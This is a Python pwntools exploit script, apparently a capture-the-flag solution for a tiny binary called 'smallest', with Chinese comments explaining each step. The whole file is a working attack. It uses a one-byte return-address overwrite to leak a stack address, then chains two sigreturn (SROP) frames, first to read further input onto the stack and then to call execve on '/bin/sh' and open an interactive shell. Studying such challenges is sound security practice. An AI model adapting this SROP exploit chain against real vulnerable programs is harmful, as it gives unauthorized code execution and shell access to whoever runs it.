#!/usr/bin/env python3
from pwn import *
import time

context.binary = elf = ELF('./smallest')
# context.log_level = 'debug'

syscall_addr = 0x4000be
start_addr   = 0x4000b0

sh = process('./smallest')


# read(0, rsp, 0x400); ret syscall_addr, 连续三次
payload = p64(start_addr) * 3
sh.send(payload)
time.sleep(0.1) # 两次 send 间隔, 防止被同一次 read 一起吃掉
# 覆盖第二个start_addr的最后一个字节变成0x4000b3，越过对rax寄存器的清零，还使得rax寄存器值变为1
# rdi = rax = 1, 下一个 syscall 恰好是 write(1, rsp, 0x400)
sh.send(b'\xb3')

# 读回 0x400 字节. data[0:8] 是我们刚塞的 0x4000b0,
# data[8:16] 是栈上紧跟的一格, 拿来当可写的栈地址用
data = sh.recvn(0x400)
stack_addr = u64(data[8:16]) & ~0xf
log.success('leak stack addr: ' + hex(stack_addr))


read = SigreturnFrame()
read.rax = constants.SYS_read # read 系统调用号
read.rdi = 0 # 文件描述符0，标准输入
read.rsi = stack_addr # 缓冲区地址
read.rdx = 0x400 # 读取的字节数
read.rsp = stack_addr # 栈顶地址
read.rip = syscall_addr

payload = flat([start_addr, syscall_addr, read])
sh.send(payload)
time.sleep(0.1)
sh.send(payload[8:8+15])        # 15 字节 -> rax 变成 15, 触发 rt_sigreturn


frame_len = len(flat([start_addr, syscall_addr, SigreturnFrame()]))
binsh_off = frame_len                     # "/bin/sh" 紧跟在 frame 后面
argv_off  = binsh_off + 8                 # argv 数组
envp_off  = argv_off + 16                 # envp 数组

log.info(f'frame_len={frame_len:#x}, binsh_off={binsh_off:#x}, '
         f'argv_off={argv_off:#x}, envp_off={envp_off:#x}')

execve = SigreturnFrame()
execve.rax = constants.SYS_execve
execve.rdi = stack_addr + binsh_off       # filename
execve.rsi = stack_addr + argv_off        # argv
execve.rdx = stack_addr + envp_off        # envp
execve.rsp = stack_addr
execve.rip = syscall_addr 

frame_payload = flat([start_addr, syscall_addr, execve])

payload = flat([
    frame_payload,
    b'/bin/sh\x00', # binsh_off
    p64(stack_addr + binsh_off), # argv[0]
    p64(0), # argv[1] = NULL
    p64(0), # envp[0] = NULL
])

sh.send(payload)
time.sleep(0.1)
sh.send(payload[8:8+15]) # 再一次让 rax = 15, 触发 rt_sigreturn

sh.interactive()